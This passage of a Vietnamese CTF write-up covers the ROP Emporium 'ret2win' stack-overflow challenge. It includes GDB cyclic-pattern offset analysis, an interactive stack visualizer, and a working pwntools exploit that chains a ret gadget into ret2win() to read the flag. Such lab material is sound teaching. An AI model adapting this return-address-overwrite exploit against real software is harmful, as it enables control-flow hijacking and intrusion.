| `32..39` | saved RBP tại `[rbp]` | Đổi giá trị RBP sau khi `leave` pop; thường gây crash ở hàm gọi nhưng chưa trực tiếp điều khiển RIP |
| `40..47` | saved RIP tại `[rbp + 8]` | 8 byte được `ret` nạp vào RIP → kiểm soát luồng |
| `48..55` | stack của `main` (slot kế tiếp sau saved RIP) | 8 byte cuối `read` còn đọc được; dùng đặt `ret2win` sau một gadget `ret` để căn stack |
| `56+` | không được ghi | `read(0, buf, 0x38)` chỉ đọc tối đa 56 byte |

### Xác nhận offset bằng cyclic pattern

Để chắc chắn offset saved RIP đúng là 40, gửi một chuỗi de Bruijn (`cyclic`) dài 100 byte, mỗi cửa sổ 8 byte là duy nhất:

```bash
python3 -c "from pwn import *; open('pat.bin','wb').write(cyclic(100, n=8))"
gdb -q ./ret2win
```

Trong GDB (binary chỉ đọc 56 byte đầu của file pattern nên phần còn lại không ảnh hưởng):

```text
pwndbg> run < pat.bin
ret2win by ROP Emporium
x86_64

For my first trick, I will attempt to fit 56 bytes of user input into 32 bytes of stack buffer!
What could possibly go wrong?
You there, may I have your input please? And don't worry about null bytes, we're using read()!

> Thank you!

Program received signal SIGSEGV, Segmentation fault.
0x0000000000400755 in pwnme ()
=> 0x400755 <pwnme+109>: ret
pwndbg> x/gx $rsp
0x7fffffffd198: 0x6161616161616166
pwndbg> p/x $rbp
$1 = 0x6161616161616165
```

Giải thích: saved RBP bị ghi đè thành `0x6161616161616165` (8 byte pattern tại offset 32), saved RIP ở đỉnh stack bị ghi đè thành `0x6161616161616166` (8 byte pattern tại offset 40). `ret` cố nạp giá trị này vào RIP; vì `0x6161616161616166` là địa chỉ không hợp lệ (non-canonical) nên CPU fault ngay tại lệnh `ret` và RIP trong GDB vẫn hiển thị `0x400755`; giá trị sắp nạp nằm ở `[rsp]`. Tìm vị trí của chuỗi trong pattern:

```python
>>> cyclic_find(0x6161616161616166, n=8)
40
```

Đúng offset 40 (`0x28`) — cũng khớp với gợi ý "40 bytes of garbage" trên trang ROP Emporium. Với kiến trúc 32-bit thì dùng `n=4` (mỗi ô stack 4 byte).

### Thử trực tiếp: payload → stack

Đoạn dưới mô phỏng frame của `pwnme` trong challenge `ret2win`: `buf[32]` ở `rbp - 0x20`, `read(0, buf, 0x38)` đọc tối đa 56 byte. Nhập payload dạng hex hoặc ASCII, bấm các preset để xem từng byte ghi vào `buf[32]`, saved RBP, saved RIP và kết quả khi `ret`. Bật thêm `stack canary (mô phỏng)` để thấy offset saved RIP tăng từ 40 lên 48 và cơ chế canary chặn payload (binary `ret2win` gốc không có canary nên phần này chỉ là mô phỏng có thêm padding).

<div class="sbo-demo" id="sbo-demo">
  <div class="sbo-head">Payload → stack visualizer</div>
  <p class="sbo-desc">Mỗi ô trong <code>buf[32]</code> hiển thị <code>offset</code> (chỉ số byte) và giá trị hex. Hàng <code>saved RBP</code> / <code>saved RIP</code> là 8 byte ngay sau buffer; <code>read(0, buf, 0x38)</code> chỉ đọc tối đa 56 byte nên chỉ ghi tới offset 55. Chế độ hex nhận cả chuỗi hex liền nhau hoặc cách nhau bởi dấu cách.</p>
  <div class="sbo-toolbar">
    <div class="sbo-modes">
      <label><input type="radio" name="sbo-mode" value="hex" checked> Hex</label>
      <label><input type="radio" name="sbo-mode" value="ascii"> ASCII</label>
      <label class="sbo-check"><input type="checkbox" id="sbo-canary"> stack canary (mô phỏng)</label>
    </div>
    <div class="sbo-presets">
      <button type="button" class="sbo-btn" data-preset="a32">32 A</button>
      <button type="button" class="sbo-btn" data-preset="a40">40 A</button>
      <button type="button" class="sbo-btn" data-preset="a48">48 A</button>
      <button type="button" class="sbo-btn primary" data-preset="win">ret2win + ret</button>
      <button type="button" class="sbo-btn" data-preset="noret">ret2win thiếu ret</button>
      <button type="button" class="sbo-btn" id="sbo-clear">Xóa</button>
    </div>
  </div>
  <textarea id="sbo-input" class="sbo-input" rows="2" spellcheck="false" autocomplete="off" aria-label="Payload"></textarea>
  <div class="sbo-err" id="sbo-err"></div>
  <div class="sbo-layout">
    <div class="sbo-stack">
      <div class="sbo-dir top">địa chỉ cao ↑ — stack mọc xuống</div>
      <div class="sbo-row" id="sbo-row-rip"></div>
      <div class="sbo-row" id="sbo-row-rbp"></div>
      <div class="sbo-row" id="sbo-row-canary"></div>
      <div class="sbo-buffer">
        <div class="sbo-buffer-head" id="sbo-buffer-head"></div>
        <div class="sbo-cells" id="sbo-cells"></div>
        <div class="sbo-buffer-foot"><span>offset 0</span><span>offset 31</span></div>
      </div>
      <div class="sbo-dir bottom">địa chỉ thấp ↓</div>
    </div>
    <div class="sbo-side">
      <div class="sbo-stats" id="sbo-stats"></div>
      <div class="sbo-verdict" id="sbo-verdict"></div>
    </div>
  </div>
</div>

<style>
.sbo-demo {
  --sbo-blue: #2f7df6;
  --sbo-blue-soft: rgba(47, 125, 246, .13);
  --sbo-blue-line: rgba(47, 125, 246, .45);
  --sbo-orange: #d97706;
  --sbo-orange-soft: rgba(245, 158, 11, .16);
  --sbo-orange-line: rgba(245, 158, 11, .5);
  --sbo-red: #dc2626;
  --sbo-red-soft: rgba(220, 38, 38, .12);
  --sbo-red-line: rgba(220, 38, 38, .45);
  --sbo-green: #16a34a;
  --sbo-green-soft: rgba(34, 197, 94, .15);
  --sbo-green-line: rgba(34, 197, 94, .45);
  --sbo-purple: #7c3aed;
  --sbo-purple-soft: rgba(124, 58, 237, .13);
  --sbo-purple-line: rgba(124, 58, 237, .45);
  --sbo-muted: var(--text-muted-color, #777);
  --sbo-border: rgba(127, 127, 127, .28);
  --sbo-mono: ui-monospace, SFMono-Regular, Menlo, Consolas, "Liberation Mono", monospace;
  margin: 1.6rem 0 2rem;
  padding: .95rem 1rem 1rem;
  border: 1px solid var(--sbo-border);
  border-radius: 12px;
  background: var(--card-bg, #fff);
  color: var(--text-color, #222);
  box-shadow: 0 8px 24px rgba(15, 23, 42, .06);
}
html[data-mode='dark'] .sbo-demo {
  --sbo-blue: #62a4ff;
  --sbo-blue-soft: rgba(98, 164, 255, .16);
  --sbo-blue-line: rgba(98, 164, 255, .5);
  --sbo-orange: #fbbf24;
  --sbo-orange-soft: rgba(251, 191, 36, .14);
  --sbo-orange-line: rgba(251, 191, 36, .5);
  --sbo-red: #f87171;
  --sbo-red-soft: rgba(248, 113, 113, .14);
  --sbo-red-line: rgba(248, 113, 113, .5);
  --sbo-green: #4ade80;
  --sbo-green-soft: rgba(74, 222, 128, .14);
  --sbo-green-line: rgba(74, 222, 128, .45);
  --sbo-purple: #a78bfa;
  --sbo-purple-soft: rgba(167, 139, 250, .14);
  --sbo-purple-line: rgba(167, 139, 250, .45);
  box-shadow: 0 8px 24px rgba(0, 0, 0, .25);
}
@media (prefers-color-scheme: dark) {
  html:not([data-mode]) .sbo-demo {
    --sbo-blue: #62a4ff;
    --sbo-blue-soft: rgba(98, 164, 255, .16);
    --sbo-blue-line: rgba(98, 164, 255, .5);
    --sbo-orange: #fbbf24;
    --sbo-orange-soft: rgba(251, 191, 36, .14);
    --sbo-orange-line: rgba(251, 191, 36, .5);
    --sbo-red: #f87171;
    --sbo-red-soft: rgba(248, 113, 113, .14);
    --sbo-red-line: rgba(248, 113, 113, .5);
    --sbo-green: #4ade80;
    --sbo-green-soft: rgba(74, 222, 128, .14);
    --sbo-green-line: rgba(74, 222, 128, .45);
    --sbo-purple: #a78bfa;
    --sbo-purple-soft: rgba(167, 139, 250, .14);
    --sbo-purple-line: rgba(167, 139, 250, .45);
    box-shadow: 0 8px 24px rgba(0, 0, 0, .25);
  }
}
.sbo-head {
  font-weight: 700;
  font-size: .98rem;
  margin-bottom: .35rem;
  display: flex;
  align-items: center;
  gap: .5rem;
}
.sbo-head::before {
  content: '';
  width: .55rem;
  height: .55rem;
  border-radius: 2px;
  background: var(--sbo-blue);
}
.sbo-desc {
  font-size: .86rem;
  color: var(--sbo-muted);
  margin: 0 0 .8rem;
}
.sbo-toolbar {
  display: flex;
  flex-direction: column;
  gap: .55rem;
  margin-bottom: .55rem;
}
.sbo-modes {
  display: flex;
  flex-wrap: wrap;
  gap: .9rem;
  font-size: .82rem;
  font-weight: 600;
}
.sbo-modes label {
  display: inline-flex;
  align-items: center;
  gap: .3rem;
  cursor: pointer;
}
.sbo-check {
  color: var(--sbo-orange);
}
.sbo-presets {
  display: flex;
  flex-wrap: wrap;
  gap: .35rem;
}
.sbo-btn {
  font-family: var(--sbo-mono);
  font-size: .74rem;
  font-weight: 600;
  padding: .3rem .55rem;
  border-radius: 7px;
  border: 1px solid var(--sbo-border);
  background: transparent;
  color: var(--text-color, #222);
  cursor: pointer;
}
.sbo-btn:hover {
  border-color: var(--sbo-blue);
  color: var(--sbo-blue);
}
.sbo-btn.primary {
  border-color: var(--sbo-blue-line);
  background: var(--sbo-blue-soft);
  color: var(--sbo-blue);
}
.sbo-input {
  width: 100%;
  box-sizing: border-box;
  font-family: var(--sbo-mono);
  font-size: .78rem;
  line-height: 1.45;
  padding: .5rem .6rem;
  border-radius: 9px;
  border: 1px solid var(--sbo-border);
  background: rgba(127, 127, 127, .06);
  color: var(--text-color, #222);
  resize: vertical;
  word-break: break-all;
}
.sbo-input:focus {
  outline: 2px solid var(--sbo-blue-line);
  border-color: var(--sbo-blue);
}
.sbo-err {
  color: var(--sbo-red);
  font-size: .78rem;
  min-height: 1.1rem;
  margin-top: .25rem;
}
.sbo-layout {
  display: grid;
  grid-template-columns: minmax(0, 1.15fr) minmax(0, .85fr);
  gap: 1rem;
  margin-top: .7rem;
}
.sbo-stack {
  border: 1px solid var(--sbo-border);
  border-radius: 10px;
  padding: .65rem .7rem;
  background: rgba(127, 127, 127, .035);
}
.sbo-dir {
  font-family: var(--sbo-mono);
  font-size: .68rem;
  color: var(--sbo-muted);
  text-align: center;
  letter-spacing: .02em;
}
.sbo-dir.top {
  margin-bottom: .35rem;
}
.sbo-dir.bottom {
  margin-top: .35rem;
}
.sbo-row {
  border-radius: 8px;
  border: 1px solid var(--sbo-border);
  padding: .35rem .45rem;
  margin-bottom: .35rem;
}
.sbo-row.good {
  border-color: var(--sbo-green-line);
  background: var(--sbo-green-soft);
}
.sbo-row.warn {
  border-color: var(--sbo-orange-line);
  background: var(--sbo-orange-soft);
}
.sbo-row.bad {
  border-color: var(--sbo-red-line);
  background: var(--sbo-red-soft);
}
.sbo-row-head {
  display: flex;
  justify-content: space-between;
  gap: .5rem;
  font-family: var(--sbo-mono);
  font-size: .68rem;
  color: var(--sbo-muted);
  margin-bottom: .25rem;
}
.sbo-row-name {
  font-weight: 700;
  color: var(--text-color, #222);
}
.sbo-row-body {
  display: flex;
  align-items: center;
  flex-wrap: wrap;
  gap: .45rem;
}
.sbo-bytes {
  display: inline-flex;
  gap: .18rem;
}
.sbo-byte {
  width: 23px;
  height: 22px;
  display: inline-flex;
  align-items: center;
  justify-content: center;
  font-family: var(--sbo-mono);
  font-size: .66rem;
  font-weight: 700;
  border-radius: 5px;
  border: 1px solid transparent;
}
.sbo-byte.empty {
  border: 1px dashed var(--sbo-border);
  color: var(--sbo-muted);
  font-weight: 400;
}
.sbo-byte.rbp {
  border-color: var(--sbo-orange-line);
  background: var(--sbo-orange-soft);
  color: var(--sbo-orange);
}
.sbo-byte.rip {
  border-color: var(--sbo-red-line);
  background: var(--sbo-red-soft);
  color: var(--sbo-red);
}
.sbo-byte.canary {
  border-color: var(--sbo-purple-line);
  background: var(--sbo-purple-soft);
  color: var(--sbo-purple);
}
.sbo-byte.canary.ok {
  border-color: var(--sbo-green-line);
  background: var(--sbo-green-soft);
  color: var(--sbo-green);
}
.sbo-byte.canary.bad {
  border-color: var(--sbo-red-line);
  background: var(--sbo-red-soft);
  color: var(--sbo-red);
}
.sbo-row-val {
  font-family: var(--sbo-mono);
  font-size: .7rem;
  color: var(--sbo-muted);
  overflow-wrap: anywhere;
}
.sbo-mono {
  font-family: var(--sbo-mono);
}
.sbo-buffer {
  border: 1px solid var(--sbo-blue-line);
  border-radius: 8px;
  padding: .4rem .45rem .3rem;
  background: var(--sbo-blue-soft);
}
.sbo-buffer-head {
  font-family: var(--sbo-mono);
  font-size: .68rem;
  font-weight: 700;
  color: var(--sbo-blue);
  margin-bottom: .3rem;
}
.sbo-cells {
  display: grid;
  grid-template-columns: repeat(16, minmax(0, 1fr));
  gap: .16rem;
}
.sbo-bcell {
  display: flex;
  flex-direction: column;
  align-items: center;
  justify-content: center;
  gap: .05rem;
  min-height: 30px;
  border-radius: 4px;
  border: 1px solid var(--sbo-blue-line);
  background: var(--sbo-blue-soft);
  font-family: var(--sbo-mono);
  line-height: 1;
}
.sbo-bcell .idx {
  font-size: .5rem;
  color: var(--sbo-muted);
}
.sbo-bcell .hex {
  font-size: .64rem;
  font-weight: 700;
  color: var(--sbo-blue);
}
.sbo-bcell.empty {
  border-style: dashed;
  background: transparent;
  opacity: .55;
}
.sbo-bcell.empty .hex {
  color: var(--sbo-muted);
  font-weight: 400;
}
.sbo-buffer-foot {
  display: flex;
  justify-content: space-between;
  font-family: var(--sbo-mono);
  font-size: .62rem;
  color: var(--sbo-muted);
  margin-top: .2rem;
}
.sbo-side {
  display: flex;
  flex-direction: column;
  gap: .65rem;
  min-width: 0;
}
.sbo-stats {
  border: 1px solid var(--sbo-border);
  border-radius: 10px;
  padding: .6rem .7rem;
  font-family: var(--sbo-mono);
  font-size: .74rem;
  line-height: 1.7;
  overflow-wrap: anywhere;
}
.sbo-stats code {
  font-family: var(--sbo-mono);
  color: var(--sbo-blue);
}
.sbo-verdict {
  border-radius: 10px;
  border: 1px solid var(--sbo-border);
  padding: .65rem .7rem;
  font-size: .8rem;
  line-height: 1.55;
  overflow-wrap: anywhere;
}
.sbo-verdict-title {
  font-weight: 700;
  margin-bottom: .25rem;
}
.sbo-verdict.info {
  border-color: var(--sbo-blue-line);
  background: var(--sbo-blue-soft);
}
.sbo-verdict.good {
  border-color: var(--sbo-green-line);
  background: var(--sbo-green-soft);
}
.sbo-verdict.good .sbo-verdict-title {
  color: var(--sbo-green);
}
.sbo-verdict.warn {
  border-color: var(--sbo-orange-line);
  background: var(--sbo-orange-soft);
}
.sbo-verdict.warn .sbo-verdict-title {
  color: var(--sbo-orange);
}
.sbo-verdict.bad {
  border-color: var(--sbo-red-line);
  background: var(--sbo-red-soft);
}
.sbo-verdict.bad .sbo-verdict-title {
  color: var(--sbo-red);
}
.sbo-verdict-body {
  color: var(--text-color, #222);
}
@media (max-width: 767px) {
  .sbo-layout {
    grid-template-columns: 1fr;
  }
  .sbo-cells {
    grid-template-columns: repeat(8, minmax(0, 1fr));
  }
  .sbo-byte {
    width: 21px;
  }
}
@media (max-width: 420px) {
  .sbo-demo {
    padding: .8rem .7rem .85rem;
  }
  .sbo-byte {
    width: 19px;
    font-size: .6rem;
  }
}
</style>

<script>
(function () {
  var root = document.getElementById('sbo-demo');
  if (!root) return;

  var WIN_HEX = '0x0000000000400756';
  var RET_HEX = '0x000000000040053e';
  var WIN_BYTES = [0x56, 0x07, 0x40, 0x00, 0x00, 0x00, 0x00, 0x00];
  var RET_BYTES = [0x3e, 0x05, 0x40, 0x00, 0x00, 0x00, 0x00, 0x00];
  var READ_MAX = 0x38;
  var BUF_SIZE = 32;
  var CANARY = [0x00, 0x5a, 0x3c, 0x91, 0xe7, 0x42, 0x8b, 0xd1];

  var input = document.getElementById('sbo-input');
  var errEl = document.getElementById('sbo-err');
  var canaryChk = document.getElementById('sbo-canary');
  var modeInputs = root.querySelectorAll('input[name="sbo-mode"]');
  var cellsEl = document.getElementById('sbo-cells');
  var bufferHead = document.getElementById('sbo-buffer-head');
  var rowRip = document.getElementById('sbo-row-rip');
  var rowRbp = document.getElementById('sbo-row-rbp');
  var rowCanary = document.getElementById('sbo-row-canary');
  var statsEl = document.getElementById('sbo-stats');
  var verdictEl = document.getElementById('sbo-verdict');

  var bytes = [];
  var mode = 'hex';

  function hx(n) {
    return (n < 16 ? '0' : '') + n.toString(16);
  }

  function bytesToHex(arr) {
    var out = [];
    for (var i = 0; i < arr.length; ++i) out.push(hx(arr[i]));
    return out.join(' ');
  }

  function bytesToAscii(arr) {
    var s = '';
    for (var i = 0; i < arr.length; ++i) {
      s += (arr[i] >= 32 && arr[i] <= 126) ? String.fromCharCode(arr[i]) : '.';
    }
    return s;
  }

  function parseHex(str) {
    var clean = str.replace(/0x/gi, '').replace(/[^0-9a-fA-F]/g, '');
    if (clean.length % 2 !== 0) return { error: 'Chuỗi hex có số ký tự lẻ.' };
    var out = [];
    for (var i = 0; i < clean.length; i += 2) out.push(parseInt(clean.substr(i, 2), 16));
    return { bytes: out };
  }

  function parseAscii(str) {
    var out = [];
    for (var i = 0; i < str.length; ++i) out.push(str.charCodeAt(i) & 0xff);
    return { bytes: out };
  }

  function presetBytes(name) {
    var out = [], i;
    function fill(n, v) { for (var k = 0; k < n; ++k) out.push(v); }
    if (name === 'a32') {
      fill(32, 0x41);
    } else if (name === 'a40') {
      fill(40, 0x41);
    } else if (name === 'a48') {
      fill(48, 0x41);
    } else if (name === 'win') {
      fill(40, 0x41);
      for (i = 0; i < 8; ++i) out.push(RET_BYTES[i]);
      for (i = 0; i < 8; ++i) out.push(WIN_BYTES[i]);
    } else if (name === 'noret') {
      fill(40, 0x41);
      for (i = 0; i < 8; ++i) out.push(WIN_BYTES[i]);
    }
    return out;
  }

  function readSlot(arr, start) {
    var b = [], count = 0, i;
    for (i = 0; i < 8; ++i) {
      var p = start + i;
      b.push(p < arr.length ? arr[p] : null);
    }
    var hex = '0x';
    for (i = 7; i >= 0; --i) {
      if (b[i] === null) {
        hex += '??';
      } else {
        hex += hx(b[i]);
        ++count;
      }
    }
    return { bytes: b, count: count, hex: hex, full: count === 8 };
  }

  function bytesHtml(slot, cls, baseOffset, compare) {
    var h = '';
    for (var i = 0; i < 8; ++i) {
      var b = slot.bytes[i];
      var c = 'sbo-byte ' + cls;
      if (b === null) {
        c += ' empty';
      } else if (compare) {
        c += (b === compare[i]) ? ' ok' : ' bad';
      }
      h += '<span class="' + c + '" title="offset ' + (baseOffset + i) + '">' +
           (b === null ? '··' : hx(b)) + '</span>';
    }
    return h;
  }

  function renderRow(el, title, addr, slot, baseOffset, cls, valueHtml) {
    el.innerHTML =
      '<div class="sbo-row-head">' +
        '<span class="sbo-row-name">' + title + '</span>' +
        '<span class="sbo-row-addr">' + addr + '</span>' +
      '</div>' +
      '<div class="sbo-row-body">' +
        '<div class="sbo-bytes">' + bytesHtml(slot, cls, baseOffset, null) + '</div>' +
        '<div class="sbo-row-val">' + valueHtml + '</div>' +
      '</div>';
  }

  function renderCanaryRow(start, data) {
    var slot = readSlot(data, start);
    var h = '';
    for (var i = 0; i < 8; ++i) {
      var b = slot.bytes[i];
      var c = 'sbo-byte canary';
      if (b === null) c += ' empty';
      else c += (b === CANARY[i]) ? ' ok' : ' bad';
      h += '<span class="' + c + '" title="offset ' + (start + i) +
           ' · canary gốc 0x' + hx(CANARY[i]) + '">' +
           (b === null ? '··' : hx(b)) + '</span>';
    }
    rowCanary.innerHTML =
      '<div class="sbo-row-head">' +
        '<span class="sbo-row-name">stack canary (mô phỏng)</span>' +
        '<span class="sbo-row-addr">[rbp - 0x08] · offset ' + start + '..' + (start + 7) + '</span>' +
      '</div>' +
      '<div class="sbo-row-body">' +
        '<div class="sbo-bytes">' + h + '</div>' +
        '<div class="sbo-row-val">mẫu: <span class="sbo-mono">00 5a 3c 91 e7 42 8b d1</span></div>' +
      '</div>';
  }

  function renderBuffer(data) {
    var h = '';
    for (var i = 0; i < BUF_SIZE; ++i) {
      var b = i < data.length ? data[i] : null;
      h += '<span class="sbo-bcell' + (b === null ? ' empty' : '') + '" title="buf[' + i +
           '] · offset ' + i + '"><span class="idx">' + i + '</span>' +
           '<span class="hex">' + (b === null ? '··' : hx(b)) + '</span></span>';
    }
    cellsEl.innerHTML = h;
  }

  function render() {
    var data = bytes.slice(0, READ_MAX);
    var canaryOn = canaryChk.checked;
    var layout = canaryOn
      ? { canary: 32, rbp: 40, rip: 48, bufLabel: 'buf[32] · rbp - 0x28 (mô phỏng canary, bỏ qua padding)' }
      : { canary: -1, rbp: 32, rip: 40, bufLabel: 'buf[32] · bắt đầu ở rbp - 0x20' };

    bufferHead.textContent = layout.bufLabel;
    renderBuffer(data);

    var rbpSlot = readSlot(data, layout.rbp);
    var ripSlot = readSlot(data, layout.rip);
    var rbpLabel = '[rbp + 0x00] · offset ' + layout.rbp + '..' + (layout.rbp + 7);
    var ripLabel = '[rbp + 0x08] · offset ' + layout.rip + '..' + (layout.rip + 7);

    rowRip.classList.remove('good', 'warn', 'bad');
    rowRbp.classList.remove('good', 'warn', 'bad');
    rowCanary.classList.remove('bad');
    rowCanary.style.display = canaryOn ? '' : 'none';

    if (canaryOn) {
      renderCanaryRow(layout.canary, data);
    }

    renderRow(rowRbp, 'saved RBP', rbpLabel, rbpSlot, layout.rbp, 'rbp',
      rbpSlot.count === 0 ? 'chưa bị ghi đè' : '= <span class="sbo-mono">' + rbpSlot.hex + '</span>');
    renderRow(rowRip, 'saved RIP', ripLabel, ripSlot, layout.rip, 'rip',
      ripSlot.count === 0 ? 'return address gốc (main, 0x4006d7)' : '= <span class="sbo-mono">' + ripSlot.hex + '</span>');

    var canaryOk = true;
    if (canaryOn) {
      var canarySlot = readSlot(data, layout.canary);
      for (var i = 0; i < 8; ++i) {
        var cb = canarySlot.bytes[i];
        if (cb !== null && cb !== CANARY[i]) canaryOk = false;
      }
    }

    var verdict = { kind: 'info', title: '', body: '' };
    var ripFull = ripSlot.full;
    var winMatches = ripFull && ripSlot.hex === WIN_HEX;
    var retMatches = ripFull && ripSlot.hex === RET_HEX;
    var nextSlot = readSlot(data, layout.rip + 8);

    if (data.length <= BUF_SIZE) {
      verdict.kind = 'info';
      verdict.title = 'Chưa tràn ra khỏi buf[32]';
      verdict.body = 'Payload mới dài ' + data.length + ' byte, chưa chạm tới saved RBP (offset ' +
        layout.rbp + ') hay saved RIP (offset ' + layout.rip + '). Chương trình chạy bình thường.';
    } else if (canaryOn && !canaryOk) {
      verdict.kind = 'bad';
      verdict.title = '*** stack smashing detected ***';
      verdict.body = 'Payload đã ghi đè stack canary ở offset ' + layout.canary + '..' + (layout.canary + 7) +
        '. Trước khi return, hàm kiểm tra canary với fs:0x28 và gọi __stack_chk_fail() → abort (SIGABRT). ' +
        'RIP không bị dùng. Muốn đi tiếp phải leak hoặc giữ nguyên 8 byte canary.';
      rowCanary.classList.add('bad');
    } else if (ripSlot.count === 0) {
      verdict.kind = 'warn';
      verdict.title = 'Đã đè saved RBP nhưng chưa chạm saved RIP';
      verdict.body = 'Payload dài ' + data.length + ' byte, dừng trước offset ' + layout.rip +
        '. Saved RBP bị đổi thành ' + rbpSlot.hex + ' nhưng return address vẫn nguyên. Chưa kiểm soát được ' +
        'RIP; khi pwnme trả về, main/libc có thể dùng RBP đã hỏng và crash, nhưng không phải do điều khiển RIP.';
      rowRbp.classList.add('warn');
    } else if (!ripFull) {
      verdict.kind = 'warn';
      verdict.title = 'Ghi đè một phần saved RIP';
      verdict.body = 'Mới có ' + ripSlot.count + '/8 byte của saved RIP bị thay, các byte còn lại vẫn là ' +
        'địa chỉ gốc. Giá trị hiện tại: ' + ripSlot.hex + '. Partial overwrite có thể dùng để nhảy lệch ' +
        'trong cùng vùng code, nhưng ở đây thường chỉ crash.';
      rowRip.classList.add('warn');
    } else if (winMatches) {
      verdict.kind = 'warn';
      verdict.title = 'RIP = ret2win() nhưng sai stack alignment';
      verdict.body = 'saved RIP = 0x400756. pwnme ret thẳng vào ret2win() làm RSP % 16 = 0 tại entry, ' +
        'trong khi ABI cần RSP % 16 = 8; system() bên trong sẽ crash ở movaps (chỉ kịp in "Well done!..." ' +
        'rồi SIGSEGV, không ra flag). Thêm một ret gadget (0x40053e) trước ret2win().';
      rowRip.classList.add('warn');
    } else if (retMatches) {
      if (nextSlot.full && nextSlot.hex === WIN_HEX) {
        verdict.kind = 'good';
        verdict.title = 'ret gadget → ret2win(): đúng alignment';
        verdict.body = 'pwnme ret → ret gadget 0x40053e → ret2win 0x400756. Tại entry của ret2win, RSP % 16 = 8 ' +
          'đúng ABI; ret2win in "Well done! Here\'s your flag:" rồi system("/bin/cat flag.txt") và thoát sạch. ' +
          'Payload 56 byte vừa đúng giới hạn read(0, buf, 0x38).';
        rowRip.classList.add('good');
      } else if (nextSlot.full) {
        verdict.kind = 'bad';
        verdict.title = 'ret gadget → địa chỉ không phải ret2win()';
        verdict.body = 'ret gadget tiêu thêm 8 byte rồi nhảy tới ' + nextSlot.hex + '. Địa chỉ này không phải ' +
          'ret2win() (0x400756) nên sẽ SIGSEGV.';
        rowRip.classList.add('bad');
      } else {
        verdict.kind = 'warn';
        verdict.title = 'RIP = ret gadget nhưng thiếu địa chỉ kế tiếp';
        verdict.body = 'Sau ret gadget cần thêm 8 byte p64(ret2win) = 56 07 40 00 00 00 00 00 ở offset ' +
          (layout.rip + 8) + '.';
        rowRip.classList.add('warn');
      }
    } else {
      verdict.kind = 'bad';
      verdict.title = ripSlot.hex === '0x4141414141414141'
        ? 'SIGSEGV với RIP = 0x4141414141414141'
        : 'SIGSEGV với RIP = ' + ripSlot.hex;
      verdict.body = 'ret nạp saved RIP thành ' + ripSlot.hex + ' và nhảy tới địa chỉ không hợp lệ. ' +
        'Offset tới saved RIP là ' + layout.rip + '.';
      rowRip.classList.add('bad');
    }

    var stats = [];
    stats.push('<div><strong>' + bytes.length + '</strong> byte payload' +
      (bytes.length > READ_MAX ? ' (read chỉ nhận tối đa ' + READ_MAX + ' byte)' : '') + '</div>');
    stats.push('<div>offset saved RIP: <strong>' + layout.rip + '</strong> (0x' + hx(layout.rip) + ')</div>');
    stats.push('<div>saved RBP: <code>' + (rbpSlot.count === 0 ? 'chưa đổi' : rbpSlot.hex) + '</code></div>');
    stats.push('<div>saved RIP: <code>' + (ripSlot.count === 0 ? 'chưa đổi' : ripSlot.hex) + '</code></div>');
    if (canaryOn) {
      stats.push('<div>canary: <code>' + (canaryOk ? 'còn nguyên' : 'ĐÃ BỊ SỬA') + '</code></div>');
    }
    if (bytes.length > READ_MAX) {
      stats.push('<div>phần dư sau offset 55: <strong>' + (bytes.length - READ_MAX) +
        '</strong> byte không được read() ghi</div>');
    }
    if (data.length > layout.rip + 8) {
      stats.push('<div>byte nằm sau saved RIP (vùng caller stack / chỗ cho ret gadget): <strong>' +
        (data.length - layout.rip - 8) + '</strong> byte</div>');
    }
    statsEl.innerHTML = stats.join('');

    verdictEl.className = 'sbo-verdict ' + verdict.kind;
    verdictEl.innerHTML = '<div class="sbo-verdict-title">' + verdict.title + '</div>' +
      '<div class="sbo-verdict-body">' + verdict.body + '</div>';
  }

  function handleInput() {
    var res = mode === 'hex' ? parseHex(input.value) : parseAscii(input.value);
    if (res.error) {
      errEl.textContent = res.error;
      return;
    }
    errEl.textContent = '';
    bytes = res.bytes;
    render();
  }

  function setMode(nextMode) {
    if (mode === nextMode) return;
    mode = nextMode;
    for (var i = 0; i < modeInputs.length; ++i) {
      modeInputs[i].checked = (modeInputs[i].value === mode);
    }
    input.value = mode === 'hex' ? bytesToHex(bytes) : bytesToAscii(bytes);
    if (mode === 'ascii') bytes = parseAscii(input.value).bytes;
    errEl.textContent = '';
    render();
  }

  for (var m = 0; m < modeInputs.length; ++m) {
    modeInputs[m].addEventListener('change', function () {
      setMode(this.value);
    });
  }

  input.addEventListener('input', handleInput);
  canaryChk.addEventListener('change', render);

  var presetBtns = root.querySelectorAll('[data-preset]');
  for (var p = 0; p < presetBtns.length; ++p) {
    presetBtns[p].addEventListener('click', function () {
      var name = this.getAttribute('data-preset');
      var b = presetBytes(name);
      mode = 'hex';
      for (var j = 0; j < modeInputs.length; ++j) {
        modeInputs[j].checked = (modeInputs[j].value === 'hex');
      }
      input.value = bytesToHex(b);
      errEl.textContent = '';
      bytes = b;
      render();
    });
  }

  document.getElementById('sbo-clear').addEventListener('click', function () {
    input.value = '';
    errEl.textContent = '';
    bytes = [];
    render();
  });

  // Initial state: 48 'A' bytes so saved RIP is overwritten with 0x41...
  bytes = presetBytes('a48');
  input.value = bytesToHex(bytes);
  render();
})();
</script>

## Exploit

### Payload gồm những gì?

Đã biết offset saved RIP là 40, địa chỉ `ret2win` là `0x400756` (do no PIE), gadget `ret` là `0x40053e`, giờ ghép payload và gửi đi.

```python
from pwn import *

elf = ELF("./ret2win")
context.binary = elf

ret2win = elf.symbols["ret2win"]             # 0x400756
ret = ROP(elf).find_gadget(["ret"]).address  # 0x40053e

io = process("./ret2win")                    # remote: io = remote("host", 1337)
io.recvuntil(b"> ")

payload  = b"A" * 40       # 32 byte buf + 8 byte saved RBP
payload += p64(ret)        # ret gadget for stack alignment
payload += p64(ret2win)    # overwrite saved RIP -> ret2win()

io.sendline(payload)
io.interactive()
```

| Thành phần | Offset | Độ dài | Giá trị | Ý nghĩa |
| --- | --- | --- | --- | --- |
| `b"A" * 40` | 0..39 | 40 | `0x41` lặp lại | 32 byte đầu lấp đầy `buf[32]`, 8 byte sau đè saved RBP (giá trị tùy ý vì `leave` chỉ pop nó vào RBP) |
| `p64(ret)` | 40..47 | 8 | `0x40053e` | Gadget `ret`, ghi đè saved RIP; tiêu thêm 8 byte để căn RSP |
| `p64(ret2win)` | 48..55 | 8 | `0x400756` | Địa chỉ `ret2win()`, được gadget `ret` nhảy tới |

Payload sau khi `p64` có dạng byte:

```text
offset 0x00: 41 41 ... (40 byte 'A')
offset 0x28: 3e 05 40 00 00 00 00 00   # 0x000000000040053e (ret)
offset 0x30: 56 07 40 00 00 00 00 00   # 0x0000000000400756 (ret2win)
```

